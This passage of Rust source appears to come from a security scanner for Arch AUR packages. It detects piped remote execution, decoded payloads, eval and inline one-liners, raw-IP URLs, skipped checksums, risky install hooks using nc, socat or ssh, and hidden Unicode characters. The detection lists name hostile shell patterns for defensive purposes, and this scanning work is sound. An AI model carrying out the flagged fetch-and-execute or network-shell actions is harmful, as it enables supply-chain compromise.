//! Static Bash AST analyzer for AUR PKGBUILD and .install scripts.

use std::borrow::Cow;
use std::collections::BTreeMap;
use std::net::Ipv4Addr;
use std::sync::OnceLock;

use regex::Regex;
use tree_sitter::{Language, Node, Parser, Tree};

use crate::model::{AnalyzerKind, Finding, Severity};

/// Returns the compiled tree-sitter-bash grammar handle.
pub fn bash_language() -> Language {
    tree_sitter_bash::LANGUAGE.into()
}

/// Parses raw Bash source into a tree-sitter syntax tree without executing it.
pub fn parse_bash(source: &str) -> Option<Tree> {
    let mut parser = Parser::new();
    parser.set_language(&bash_language()).ok()?;
    // Passing None performs a fresh full parse rather than an incremental re-parse.
    parser.parse(source, None)
}

/// Converts a tree-sitter node's 0-based start row into a 1-based line number.
pub fn node_start_line(node: Node<'_>) -> Option<u32> {
    node.start_position()
        .row
        .checked_add(1)
        .and_then(|line| u32::try_from(line).ok())
}

/// Borrows the exact source slice covered by a syntax node without allocating.
pub fn node_text<'a>(node: Node<'_>, source: &'a str) -> &'a str {
    node.utf8_text(source.as_bytes()).unwrap_or("")
}

/// Lazily compiled regex matching HTTP/HTTPS/FTP URLs with raw IPv4 hosts.
fn raw_ip_url_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)\b(?:https?|ftp)://(\d{1,3}(?:\.\d{1,3}){3})(?::\d+)?(?:[/?&#'"\s]|$)"#)
            .expect("raw IP URL regex must compile")
    })
}

/// Borrowed view of a parsed command's effective binary name and args.
#[derive(Debug, Clone)]
struct CommandView<'a> {
    // Unwrapped past sudo/env and any leading directory path.
    binary: &'a str,
    args: Vec<&'a str>,
}

/// Walks a syntax tree top-to-bottom, calling visit on every named node.
fn walk_tree<'a>(root: Node<'a>, mut visit: impl FnMut(Node<'a>)) {
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        visit(node);
        let mut cursor = node.walk();
        let start = stack.len();
        stack.extend(node.named_children(&mut cursor));
        // Reverse the newly pushed children so the leftmost child is popped first.
        stack[start..].reverse();
    }
}

/// Strips surrounding quotes and any leading directory path from a command token.
fn normalize_binary_name(raw: &str) -> &str {
    let unquoted = raw.trim_matches(|c| c == '"' || c == '\'');
    unquoted.rsplit('/').next().unwrap_or(unquoted)
}

/// Unwraps transparent wrapper nodes (like redirected_statement) to reach a command.
fn unwrap_command_node(mut node: Node<'_>) -> Option<Node<'_>> {
    loop {
        match node.kind() {
            "command" => return Some(node),
            "redirected_statement" => {
                node = node.child_by_field_name("body")?;
            }
            _ => return None,
        }
    }
}

/// True when flag expects a following value token for wrapper.
fn wrapper_flag_takes_value(wrapper: &str, flag: &str) -> bool {
    // Inline `--opt=val` already carries its value in the same token.
    if flag.contains('=') {
        return false;
    }

    if flag.starts_with("--") {
        return match wrapper {
            "sudo" => matches!(
                flag,
                "--user"
                    | "--group"
                    | "--chdir"
                    | "--host"
                    | "--prompt"
                    | "--role"
                    | "--type"
                    | "--command-timeout"
                    | "--other-user"
            ),
            "env" => matches!(flag, "--unset" | "--chdir"),
            _ => false,
        };
    }

    if let Some(short) = flag.strip_prefix('-')
        && let Some(last) = short.chars().last()
    {
        return match wrapper {
            "sudo" => matches!(
                last,
                'u' | 'g' | 'C' | 'D' | 'h' | 'p' | 'r' | 't' | 'T' | 'U'
            ),
            "doas" | "env" => matches!(last, 'u' | 'C'),
            "exec" => last == 'a',
            _ => false,
        };
    }

    false
}

/// Extracts the effective binary name and argument slices from a Bash command node.
fn extract_command_view<'a>(node: Node<'_>, source: &'a str) -> Option<CommandView<'a>> {
    let cmd_node = unwrap_command_node(node)?;
    let mut cursor = cmd_node.walk();
    let mut tokens: Vec<&'a str> = Vec::new();

    for child in cmd_node.named_children(&mut cursor) {
        match child.kind() {
            // Skip prefix env assignments (`LANG=C cmd`), redirects (`2>/dev/null`), and comments.
            "variable_assignment"
            | "file_redirect"
            | "herestring_redirect"
            | "heredoc_redirect"
            | "comment" => continue,
            _ => {
                let text = node_text(child, source);
                if !text.is_empty() {
                    tokens.push(text);
                }
            }
        }
    }

    if tokens.is_empty() {
        return None;
    }

    // Unwrap privilege/launcher prefixes (`sudo`, `doas`, `env`, `command`, `exec`).
    let mut idx = 0;
    while idx < tokens.len() {
        let candidate = normalize_binary_name(tokens[idx]);
        if matches!(candidate, "sudo" | "doas" | "env" | "command" | "exec") {
            idx += 1;
            while idx < tokens.len() {
                let tok = tokens[idx];
                if tok == "--" {
                    idx += 1;
                    break;
                }
                if tok.starts_with('-') {
                    idx += 1;
                    if wrapper_flag_takes_value(candidate, tok) && idx < tokens.len() {
                        idx += 1;
                    }
                    continue;
                }
                if tok.contains('=') {
                    idx += 1;
                    continue;
                }
                break;
            }
            continue;
        }

        return Some(CommandView {
            binary: candidate,
            args: tokens[idx + 1..].to_vec(),
        });
    }

    None
}

/// True when binary fetches remote content over the network.
fn is_remote_fetcher(binary: &str) -> bool {
    matches!(binary, "curl" | "wget" | "fetch" | "aria2c")
}

/// True when binary is a shell interpreter.
fn is_shell_interpreter(binary: &str) -> bool {
    matches!(
        binary,
        "sh" | "bash" | "dash" | "zsh" | "ash" | "ksh" | "fish"
    )
}

/// True when binary is a non-shell script interpreter that can execute code from stdin or files.
fn is_script_interpreter(binary: &str) -> bool {
    is_python_binary(binary) || matches!(binary, "perl" | "ruby" | "node" | "nodejs" | "php")
}

/// True when a script interpreter invocation executes code from stdin rather than a local script/module.
fn script_interpreter_reads_stdin(cmd: &CommandView<'_>) -> bool {
    // Skip benign data-filter pipes like `curl ... | python3 -m json.tool` or `python3 parse.py`
    // so only stdin-executing invocations (`python3`, `python3 -`, `perl`, `node`, `ruby`) trip R-SH01.
    // Inline `-c`/`-e` flags are already handled separately by R-SH02.
    let mut after_double_dash = false;
    for arg in &cmd.args {
        if !after_double_dash {
            if *arg == "-" {
                return true;
            }
            if *arg == "--" {
                after_double_dash = true;
                continue;
            }

            let non_stdin_flag = if is_python_binary(cmd.binary) {
                has_short_flag(arg, 'c') || has_short_flag(arg, 'm')
            } else if cmd.binary == "perl" {
                has_short_flag(arg, 'e') || has_short_flag(arg, 'E')
            } else if cmd.binary == "ruby" {
                has_short_flag(arg, 'e')
            } else if matches!(cmd.binary, "node" | "nodejs") {
                *arg == "--eval"
                    || arg.starts_with("--eval=")
                    || *arg == "--print"
                    || has_short_flag(arg, 'e')
                    || has_short_flag(arg, 'p')
            } else if cmd.binary == "php" {
                has_short_flag(arg, 'r')
            } else {
                false
            };

            if non_stdin_flag {
                return false;
            }
            if arg.starts_with('-') {
                continue;
            }
        }
        return false;
    }
    true
}

/// True when cmd executes piped code from stdin (shells or script interpreters).
fn is_piped_execution_sink(cmd: &CommandView<'_>) -> bool {
    is_shell_interpreter(cmd.binary)
        || (is_script_interpreter(cmd.binary) && script_interpreter_reads_stdin(cmd))
}

/// True when binary executes a script path supplied via `<(...)` process substitution.
fn is_process_sub_sink(binary: &str) -> bool {
    is_shell_interpreter(binary)
        || is_script_interpreter(binary)
        || matches!(binary, "source" | ".")
}

/// True when arg is a decode flag (e.g. -d, -D, --decode, -di).
fn has_decode_flag(arg: &str) -> bool {
    arg == "--decode" || arg == "-decode" || has_short_flag(arg, 'd') || has_short_flag(arg, 'D')
}

/// True when cmd decodes encoded payloads (like base64 -d or openssl base64 -d).
fn is_decoder_command(cmd: &CommandView<'_>) -> bool {
    match cmd.binary {
        "base64" | "base32" => cmd.args.iter().any(|arg| has_decode_flag(arg)),
        "openssl" => {
            let is_encoding_subcmd = cmd.args.iter().any(|arg| matches!(*arg, "base64" | "enc"));
            is_encoding_subcmd && cmd.args.iter().any(|arg| has_decode_flag(arg))
        }
        _ => false,
    }
}

/// Source kind discovered inside an input `<(...)` process substitution.
#[derive(Debug, Clone, Copy)]
enum ProcSubSource<'a> {
    Remote(&'a str),
    Decoder(&'a str),
}

/// Scans an input `<(...)` process substitution node for remote fetchers or payload decoders.
fn inspect_process_substitution<'a>(
    proc_sub: Node<'a>,
    source: &'a str,
) -> Option<ProcSubSource<'a>> {
    // Only input `<(...)` feeds a generated script into the outer command; `>(...)` is output-only.
    if !node_text(proc_sub, source).starts_with("<(") {
        return None;
    }

    let mut found: Option<ProcSubSource<'a>> = None;
    walk_tree(proc_sub, |inner| {
        if inner.kind() != "command" {
            return;
        }
        let Some(cmd) = extract_command_view(inner, source) else {
            return;
        };
        if is_remote_fetcher(cmd.binary) {
            if !matches!(found, Some(ProcSubSource::Remote(_))) {
                found = Some(ProcSubSource::Remote(cmd.binary));
            }
        } else if is_decoder_command(&cmd) && found.is_none() {
            found = Some(ProcSubSource::Decoder(cmd.binary));
        }
    });
    found
}

/// Pushes an R-SH01 finding for a remote or decoded `<(...)` process substitution.
fn emit_proc_sub_finding(
    binary: &str,
    src: ProcSubSource<'_>,
    line: Option<u32>,
    findings: &mut Vec<Finding>,
) {
    let message = match src {
        ProcSubSource::Remote(fetcher) => format!(
            "Remote process substitution: `{fetcher}` output executed directly via `{binary}`"
        ),
        ProcSubSource::Decoder(decoder) => format!(
            "Encoded process substitution: `{decoder}` decoded payload executed via `{binary}`"
        ),
    };
    findings.push(Finding {
        rule_id: "R-SH01".to_string(),
        severity: Severity::Critical,
        analyzer: AnalyzerKind::TreeSitterBash,
        line,
        message,
    });
}

/// Checks direct input `< <(cmd)` file redirects attached to a node for R-SH01.
fn check_proc_sub_file_redirects(
    parent: Node<'_>,
    binary: &str,
    source: &str,
    findings: &mut Vec<Finding>,
) -> bool {
    let mut cursor = parent.walk();
    for child in parent.named_children(&mut cursor) {
        if child.kind() != "file_redirect" {
            continue;
        }
        let Some(dest) = child.child_by_field_name("destination") else {
            continue;
        };
        if dest.kind() != "process_substitution" {
            continue;
        }
        let is_input_redirect = source
            .get(child.start_byte()..dest.start_byte())
            .is_some_and(|op| op.contains('<'));
        if !is_input_redirect {
            continue;
        }
        if let Some(src) = inspect_process_substitution(dest, source) {
            emit_proc_sub_finding(binary, src, node_start_line(parent), findings);
            return true;
        }
    }
    false
}

/// Checks a Bash command node for R-SH01 process substitution execution (`bash <(curl ...)`, `source <(wget ...)`).
fn check_process_substitution_command(node: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    let Some(cmd) = extract_command_view(node, source) else {
        return;
    };
    if !is_process_sub_sink(cmd.binary) {
        return;
    }

    // Handle prefix input redirects (`< <(curl ...) bash`) attached directly to `command`.
    if check_proc_sub_file_redirects(node, cmd.binary, source, findings) {
        return;
    }

    let mut cursor = node.walk();
    for child in node.named_children(&mut cursor) {
        if matches!(
            child.kind(),
            "command_name"
                | "variable_assignment"
                | "file_redirect"
                | "herestring_redirect"
                | "heredoc_redirect"
                | "comment"
        ) {
            continue;
        }

        let detected = if child.kind() == "process_substitution" {
            inspect_process_substitution(child, source)
        } else if child.kind() == "concatenation" {
            let mut inner_cursor = child.walk();
            child
                .named_children(&mut inner_cursor)
                .filter(|part| part.kind() == "process_substitution")
                .find_map(|part| inspect_process_substitution(part, source))
        } else {
            None
        };

        if let Some(src) = detected {
            emit_proc_sub_finding(cmd.binary, src, node_start_line(node), findings);
            return;
        }
    }
}

/// Checks a redirected_statement for R-SH01 input redirects like `bash < <(curl ...)`.
fn check_process_substitution_redirect(node: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    let Some(cmd) = extract_command_view(node, source) else {
        return;
    };
    if !is_process_sub_sink(cmd.binary) {
        return;
    }

    check_proc_sub_file_redirects(node, cmd.binary, source, findings);
}

/// Checks a Bash pipeline node for R-SH01 (piped remote or encoded execution).
fn check_piped_execution(pipeline: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    let mut cursor = pipeline.walk();
    let mut remote_source: Option<&str> = None;
    let mut decoder_source: Option<&str> = None;

    for stage in pipeline.named_children(&mut cursor) {
        let Some(cmd) = extract_command_view(stage, source) else {
            continue;
        };

        if is_piped_execution_sink(&cmd) {
            if let Some(fetcher) = remote_source {
                findings.push(Finding {
                    rule_id: "R-SH01".to_string(),
                    severity: Severity::Critical,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    line: node_start_line(pipeline),
                    message: format!(
                        "Remote piped execution: `{fetcher}` output piped directly into `{}`",
                        cmd.binary
                    ),
                });
                return;
            }
            if let Some(decoder) = decoder_source {
                findings.push(Finding {
                    rule_id: "R-SH01".to_string(),
                    severity: Severity::Critical,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    line: node_start_line(pipeline),
                    message: format!(
                        "Encoded piped execution: `{decoder}` decoded payload piped into `{}`",
                        cmd.binary
                    ),
                });
                return;
            }
        }

        if remote_source.is_none() && is_remote_fetcher(cmd.binary) {
            remote_source = Some(cmd.binary);
        }
        if decoder_source.is_none() && is_decoder_command(&cmd) {
            decoder_source = Some(cmd.binary);
        }
    }
}

/// True when arg is a short-option bundle containing flag.
fn has_short_flag(arg: &str, flag: char) -> bool {
    if let Some(short_flags) = arg.strip_prefix('-')
        && !short_flags.starts_with('-')
    {
        return short_flags.contains(flag);
    }
    false
}

/// True for python, python2, python3, or versioned names like python3.12.
fn is_python_binary(binary: &str) -> bool {
    match binary.strip_prefix("python") {
        Some("") => true,
        Some(suffix) => {
            suffix.starts_with(|c: char| c.is_ascii_digit())
                && suffix.chars().all(|c| c.is_ascii_digit() || c == '.')
        }
        None => false,
    }
}

/// Checks a Bash command node for R-SH02 obfuscation or inline execution.
fn check_obfuscation_command(node: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    let Some(cmd) = extract_command_view(node, source) else {
        return;
    };

    let reason = if cmd.binary == "eval" && !cmd.args.is_empty() {
        Some("Dynamic shell evaluation via `eval`")
    } else if cmd.binary == "xxd"
        && cmd
            .args
            .iter()
            .any(|arg| *arg == "--revert" || has_short_flag(arg, 'r'))
    {
        Some("Hex payload decoding via `xxd -r`")
    } else if is_python_binary(cmd.binary) && cmd.args.iter().any(|arg| has_short_flag(arg, 'c')) {
        Some("Inline script execution via `python -c` one-liner")
    } else if cmd.binary == "perl"
        && cmd
            .args
            .iter()
            .any(|arg| has_short_flag(arg, 'e') || has_short_flag(arg, 'E'))
    {
        Some("Inline script execution via `perl -e` one-liner")
    } else if cmd.binary == "ruby" && cmd.args.iter().any(|arg| has_short_flag(arg, 'e')) {
        Some("Inline script execution via `ruby -e` one-liner")
    } else if matches!(cmd.binary, "node" | "nodejs")
        && cmd
            .args
            .iter()
            .any(|arg| *arg == "--eval" || has_short_flag(arg, 'e'))
    {
        Some("Inline script execution via `node -e` one-liner")
    } else if cmd.binary == "php" && cmd.args.iter().any(|arg| has_short_flag(arg, 'r')) {
        Some("Inline script execution via `php -r` one-liner")
    } else {
        None
    };

    if let Some(message) = reason {
        findings.push(Finding {
            rule_id: "R-SH02".to_string(),
            severity: Severity::High,
            analyzer: AnalyzerKind::TreeSitterBash,
            line: node_start_line(node),
            message: message.to_string(),
        });
    }
}

/// Checks a non-comment Bash token for R-SH02 raw IPv4 URLs.
fn check_raw_ip_url(node: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    let text = node_text(node, source);
    // Fast-path check so normal tokens never invoke the regex engine.
    if !text.contains("://") {
        return;
    }

    if let Some(caps) = raw_ip_url_regex().captures(text)
        && let Some(ip_match) = caps.get(1)
        && let Ok(ip) = ip_match.as_str().parse::<Ipv4Addr>()
        && !ip.is_loopback()
    {
        findings.push(Finding {
            rule_id: "R-SH02".to_string(),
            severity: Severity::High,
            analyzer: AnalyzerKind::TreeSitterBash,
            line: node_start_line(node),
            message: format!("Raw IPv4 URL detected (`{ip}`); bypasses domain reputation"),
        });
    }
}

// Supported Arch makepkg checksum array base names.
const CHECKSUM_ARRAY_PREFIXES: &[&str] = &[
    "cksums",
    "md5sums",
    "sha1sums",
    "sha224sums",
    "sha256sums",
    "sha384sums",
    "sha512sums",
    "b2sums",
];

/// Single element from a Bash array literal with its 1-based line.
#[derive(Debug, Clone, Copy)]
struct ArrayItem<'a> {
    raw: &'a str,
    line: Option<u32>,
}

/// Strips one pair of matching outer quotes without allocating.
fn strip_outer_quotes(raw: &str) -> &str {
    if raw.len() >= 2
        && ((raw.starts_with('"') && raw.ends_with('"'))
            || (raw.starts_with('\'') && raw.ends_with('\'')))
    {
        &raw[1..raw.len() - 1]
    } else {
        raw
    }
}

/// Arch suffix ("" or "x86_64") if var_name is a source array.
fn source_arch_suffix(var_name: &str) -> Option<&str> {
    if var_name == "source" {
        return Some("");
    }
    if let Some(arch) = var_name.strip_prefix("source_")
        && !arch.is_empty()
    {
        return Some(arch);
    }
    None
}

/// Arch suffix ("" or "x86_64") if var_name is a *sums array.
fn checksum_arch_suffix(var_name: &str) -> Option<&str> {
    for prefix in CHECKSUM_ARRAY_PREFIXES {
        if var_name == *prefix {
            return Some("");
        }
        if let Some(rest) = var_name.strip_prefix(prefix)
            && let Some(arch) = rest.strip_prefix('_')
            && !arch.is_empty()
        {
            return Some(arch);
        }
    }
    None
}

/// True when a source=() entry is a non-VCS remote download (http, https, ftp).
fn is_non_vcs_remote_source(raw: &str) -> bool {
    let trimmed = strip_outer_quotes(raw);
    // Strip optional `custom-name::URL` rename prefix used by makepkg.
    let target = trimmed
        .split_once("::")
        .map_or(trimmed, |(_, rhs)| strip_outer_quotes(rhs));

    let Some((scheme, rest)) = target.split_once("://") else {
        return false;
    };

    // Reject VCS schemes (`git+https`, `git`, `svn+https`, etc.) and local `file://` URLs.
    if !(scheme.eq_ignore_ascii_case("http")
        || scheme.eq_ignore_ascii_case("https")
        || scheme.eq_ignore_ascii_case("ftp"))
    {
        return false;
    }

    // Detached GPG signatures legitimately use `SKIP` when verified via `validpgpkeys`.
    let path_part = rest.split(['?', '#']).next().unwrap_or(rest);
    let filename = path_part.rsplit('/').next().unwrap_or("");
    if let Some((_, ext)) = filename.rsplit_once('.')
        && (ext.eq_ignore_ascii_case("sig")
            || ext.eq_ignore_ascii_case("asc")
            || ext.eq_ignore_ascii_case("sign"))
    {
        return false;
    }

    true
}

/// Extracts non-comment elements from a Bash array node in source order.
fn extract_array_items<'a>(array_node: Node<'_>, source: &'a str) -> Vec<ArrayItem<'a>> {
    let mut cursor = array_node.walk();
    array_node
        .named_children(&mut cursor)
        .filter(|child| child.kind() != "comment")
        .map(|child| ArrayItem {
            raw: node_text(child, source),
            line: node_start_line(child),
        })
        .collect()
}

/// True when node sits anywhere inside a Bash function body.
fn is_inside_function(mut node: Node<'_>) -> bool {
    while let Some(parent) = node.parent() {
        if parent.kind() == "function_definition" {
            return true;
        }
        node = parent;
    }
    false
}

/// Expands `$url`, `${url}`, and `${url%/}` inside a source entry without allocating when absent.
fn expand_url_var<'a>(raw: &'a str, pkg_url: Option<&str>) -> Cow<'a, str> {
    // Single-quoted raw strings never expand variables in Bash.
    if raw.len() >= 2 && raw.starts_with('\'') && raw.ends_with('\'') {
        return Cow::Borrowed(&raw[1..raw.len() - 1]);
    }

    let trimmed = strip_outer_quotes(raw);
    let Some(url) = pkg_url.filter(|value| !value.is_empty()) else {
        return Cow::Borrowed(trimmed);
    };

    if !trimmed.contains("$url") && !trimmed.contains("${url") {
        return Cow::Borrowed(trimmed);
    }

    let mut out = String::with_capacity(trimmed.len() + url.len());
    let mut rest = trimmed;

    while let Some(pos) = rest.find('$') {
        out.push_str(&rest[..pos]);
        let after_dollar = &rest[pos + 1..];

        if let Some(after) = after_dollar.strip_prefix("{url}") {
            out.push_str(url);
            rest = after;
        } else if let Some(after) = after_dollar.strip_prefix("{url%/}") {
            // Common Arch PKGBUILD idiom to avoid double slashes when `$url` ends with `/`.
            out.push_str(url.strip_suffix('/').unwrap_or(url));
            rest = after;
        } else if let Some(after) = after_dollar.strip_prefix("url")
            && !after
                .as_bytes()
                .first()
                .is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'_')
        {
            // Check identifier boundary so `$url_other` isn't misread as `$url`.
            out.push_str(url);
            rest = after;
        } else {
            out.push('$');
            rest = after_dollar;
        }
    }

    out.push_str(rest);
    Cow::Owned(out)
}

/// Checks PKGBUILD source=() and *sums=() arrays for R-AUR03 (SKIP on remote downloads).
fn check_skip_checksums(root: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    let mut pkg_url: Option<&str> = None;
    let mut sources: BTreeMap<&str, Vec<ArrayItem<'_>>> = BTreeMap::new();
    let mut checksums: BTreeMap<(&str, &str), Vec<ArrayItem<'_>>> = BTreeMap::new();

    walk_tree(root, |node| {
        if node.kind() != "variable_assignment" {
            return;
        }
        let Some(name_node) = node.child_by_field_name("name") else {
            return;
        };
        let Some(value_node) = node.child_by_field_name("value") else {
            return;
        };

        let var_name = node_text(name_node, source);
        if var_name == "url" && value_node.kind() != "array" && !is_inside_function(node) {
            // Ignore local `url=` assignments inside `build()`/`package()` so they can't
            // overwrite the top-level PKGBUILD `url` metadata.
            let value = strip_outer_quotes(node_text(value_node, source)).trim();
            if !value.is_empty() {
                pkg_url = Some(value);
            }
            return;
        }

        if value_node.kind() != "array" {
            return;
        }

        let is_append = source
            .get(name_node.end_byte()..value_node.start_byte())
            .is_some_and(|op| op.contains("+="));
        let items = extract_array_items(value_node, source);

        if let Some(arch) = source_arch_suffix(var_name) {
            if is_append {
                sources.entry(arch).or_default().extend(items);
            } else {
                sources.insert(arch, items);
            }
        } else if let Some(arch) = checksum_arch_suffix(var_name) {
            if is_append {
                checksums.entry((arch, var_name)).or_default().extend(items);
            } else {
                checksums.insert((arch, var_name), items);
            }
        }
    });

    for ((arch, var_name), sum_items) in &checksums {
        let Some(src_items) = sources.get(arch) else {
            continue;
        };

        for (src, sum) in src_items.iter().zip(sum_items.iter()) {
            if strip_outer_quotes(sum.raw) != "SKIP" {
                continue;
            }
            let resolved_src = expand_url_var(src.raw, pkg_url);
            if is_non_vcs_remote_source(&resolved_src) {
                findings.push(Finding {
                    rule_id: "R-AUR03".to_string(),
                    severity: Severity::Warn,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    line: sum.line,
                    message: format!(
                        "Checksum skipped (`SKIP`) in `{var_name}` for non-VCS remote source `{resolved_src}`"
                    ),
                });
            }
        }
    }
}

// Pacman lifecycle hooks that run as root from .install scripts.
const INSTALL_HOOK_FUNCTIONS: &[&str] = &[
    "pre_install",
    "post_install",
    "pre_upgrade",
    "post_upgrade",
    "pre_remove",
    "post_remove",
];

/// True when a shell arg targets /etc or a path inside /etc/.
fn targets_etc_path(raw: &str) -> bool {
    let cleaned = strip_outer_quotes(raw);
    // Handle `dd of=/etc/...` output path assignments as well as plain path arguments.
    let path = cleaned.strip_prefix("of=").unwrap_or(cleaned);
    let path = strip_outer_quotes(path);
    path == "/etc" || path.starts_with("/etc/")
}

/// True when sed uses in-place editing (-i or --in-place).
fn is_sed_in_place(args: &[&str]) -> bool {
    args.iter().any(|arg| {
        *arg == "--in-place" || arg.starts_with("--in-place=") || has_short_flag(arg, 'i')
    })
}

/// True when cmd writes to or mutates files under /etc.
fn is_etc_mutating_command(cmd: &CommandView<'_>) -> bool {
    let is_writer = matches!(
        cmd.binary,
        "cp" | "mv"
            | "rm"
            | "install"
            | "ln"
            | "chmod"
            | "chown"
            | "chgrp"
            | "tee"
            | "touch"
            | "mkdir"
            | "dd"
    ) || (cmd.binary == "sed" && is_sed_in_place(&cmd.args));

    is_writer && cmd.args.iter().any(|arg| targets_etc_path(arg))
}

/// True when binary opens outbound or remote network connections.
fn is_privileged_network_binary(binary: &str) -> bool {
    is_remote_fetcher(binary)
        || matches!(binary, "nc" | "ncat" | "netcat" | "socat" | "ssh" | "scp")
}

/// Checks a command node inside an .install hook for R-AUR04.
fn check_install_hook_command(
    hook_name: &str,
    node: Node<'_>,
    source: &str,
    findings: &mut Vec<Finding>,
) {
    let Some(cmd) = extract_command_view(node, source) else {
        return;
    };

    let message = if cmd.binary == "systemctl"
        && let Some(subcmd) = cmd.args.iter().copied().find(|arg| {
            matches!(
                *arg,
                "enable" | "start" | "restart" | "reenable" | "unmask" | "preset"
            )
        }) {
        Some(format!(
            "Install hook `{hook_name}` activates systemd units via `systemctl {subcmd}`"
        ))
    } else if is_etc_mutating_command(&cmd) {
        Some(format!(
            "Install hook `{hook_name}` modifies files under `/etc` via `{}`",
            cmd.binary
        ))
    } else if is_privileged_network_binary(cmd.binary) {
        Some(format!(
            "Install hook `{hook_name}` runs privileged network command `{}`",
            cmd.binary
        ))
    } else if is_shell_interpreter(cmd.binary)
        && cmd.args.iter().any(|arg| has_short_flag(arg, 'c'))
    {
        Some(format!(
            "Install hook `{hook_name}` spawns privileged inline shell `{} -c`",
            cmd.binary
        ))
    } else if matches!(
        cmd.binary,
        "usermod" | "useradd" | "passwd" | "visudo" | "crontab"
    ) {
        Some(format!(
            "Install hook `{hook_name}` invokes privileged system command `{}`",
            cmd.binary
        ))
    } else {
        None
    };

    if let Some(message) = message {
        findings.push(Finding {
            rule_id: "R-AUR04".to_string(),
            severity: Severity::High,
            analyzer: AnalyzerKind::TreeSitterBash,
            line: node_start_line(node),
            message,
        });
    }
}

/// Checks a file_redirect inside an .install hook for direct writes to /etc.
fn check_install_hook_redirect(
    hook_name: &str,
    node: Node<'_>,
    source: &str,
    findings: &mut Vec<Finding>,
) {
    // Ignore input-only redirects (`< /etc/os-release`); only output redirects contain `>`.
    if !node_text(node, source).contains('>') {
        return;
    }

    let Some(dest_node) = node.child_by_field_name("destination") else {
        return;
    };
    let dest = node_text(dest_node, source);
    if targets_etc_path(dest) {
        findings.push(Finding {
            rule_id: "R-AUR04".to_string(),
            severity: Severity::High,
            analyzer: AnalyzerKind::TreeSitterBash,
            line: node_start_line(node),
            message: format!(
                "Install hook `{hook_name}` writes directly to `{}` via shell redirection",
                strip_outer_quotes(dest)
            ),
        });
    }
}

/// Walks pacman lifecycle hooks in an .install script and emits R-AUR04 findings.
fn check_install_hooks(root: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    walk_tree(root, |node| {
        if node.kind() != "function_definition" {
            return;
        }
        let Some(name_node) = node.child_by_field_name("name") else {
            return;
        };
        let hook_name = node_text(name_node, source);
        if !INSTALL_HOOK_FUNCTIONS.contains(&hook_name) {
            return;
        }
        let Some(body_node) = node.child_by_field_name("body") else {
            return;
        };

        walk_tree(body_node, |inner| match inner.kind() {
            "command" => check_install_hook_command(hook_name, inner, source, findings),
            "file_redirect" => check_install_hook_redirect(hook_name, inner, source, findings),
            _ => {}
        });
    });
}

/// Fallback warning when tree-sitter fails to produce a syntax tree.
fn parse_failure_finding() -> Finding {
    Finding {
        rule_id: "R-SH00".to_string(),
        severity: Severity::Warn,
        analyzer: AnalyzerKind::TreeSitterBash,
        line: Some(1),
        message: "Failed to initialize Bash AST parser for static inspection".to_string(),
    }
}

/// True when `ch` is a Unicode BiDi control or zero-width spoofing character (Trojan Source).
const fn is_trojan_source_char(ch: char) -> bool {
    matches!(
        ch,
        // BiDi embeddings, overrides, isolates, and directional marks (CVE-2021-42574).
        '\u{061C}'
            | '\u{200E}'..='\u{200F}'
            | '\u{202A}'..='\u{202E}'
            | '\u{2066}'..='\u{2069}'
            // Zero-width format chars used for invisible identifier/string spoofing.
            | '\u{200B}'..='\u{200D}'
            | '\u{2060}'
            | '\u{FEFF}'
    )
}

/// Scans raw shell source lines for hidden BiDi overrides and zero-width characters (R-SH02).
fn check_trojan_source_chars(source: &str, findings: &mut Vec<Finding>) {
    for (idx, line) in source.lines().enumerate() {
        let Some(ch) = line.chars().enumerate().find_map(|(col, ch)| {
            // Allow a standard UTF-8 BOM at byte 0, but flag any other U+FEFF.
            if idx == 0 && col == 0 && ch == '\u{FEFF}' {
                return None;
            }
            is_trojan_source_char(ch).then_some(ch)
        }) else {
            continue;
        };

        let line_no = idx.checked_add(1).and_then(|n| u32::try_from(n).ok());
        findings.push(Finding {
            rule_id: "R-SH02".to_string(),
            severity: Severity::High,
            analyzer: AnalyzerKind::TreeSitterBash,
            line: line_no,
            message: format!(
                "Hidden Unicode BiDi/zero-width spoofing character (U+{:04X}) detected",
                u32::from(ch)
            ),
        });
    }
}

/// Runs shell security rules shared by PKGBUILD and .install files.
fn scan_common_shell_rules(root: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    check_trojan_source_chars(source, findings);
    walk_tree(root, |node| match node.kind() {
        "pipeline" => check_piped_execution(node, source, findings),
        "redirected_statement" => check_process_substitution_redirect(node, source, findings),
        "command" => {
            check_process_substitution_command(node, source, findings);
            check_obfuscation_command(node, source, findings);
        }
        "word" | "string_content" | "raw_string" => check_raw_ip_url(node, source, findings),
        _ => {}
    });
}

/// Returns the enclosing Bash function name if node sits inside a function body.
fn enclosing_function_name<'a>(mut node: Node<'a>, source: &'a str) -> Option<&'a str> {
    while let Some(parent) = node.parent() {
        if parent.kind() == "function_definition" {
            return parent
                .child_by_field_name("name")
                .map(|name| node_text(name, source));
        }
        node = parent;
    }
    None
}

/// Evaluates a simple Bash scalar node, expanding `$pkgname`/`$pkgbase` without executing code.
fn eval_bash_scalar_node(
    node: Node<'_>,
    source: &str,
    pkgname: &str,
    pkgbase: &str,
    out: &mut String,
) {
    match node.kind() {
        "raw_string" => {
            // Single-quoted strings are literal in Bash — never expand variables inside them.
            out.push_str(strip_outer_quotes(node_text(node, source)));
        }
        "string" => {
            // Walk byte offsets inside `"..."` so literal text/whitespace around expansions
            // is preserved intact while leaving command substitutions (`$(...)`) unexpanded.
            let raw = node_text(node, source);
            let inner_start = node.start_byte() + usize::from(raw.starts_with('"'));
            let inner_end = node
                .end_byte()
                .saturating_sub(usize::from(raw.ends_with('"')));
            let mut pos = inner_start;
            let mut cursor = node.walk();

            for child in node.named_children(&mut cursor) {
                if matches!(child.kind(), "simple_expansion" | "expansion") {
                    if child.start_byte() > pos
                        && let Some(gap) = source.get(pos..child.start_byte())
                    {
                        out.push_str(gap);
                    }
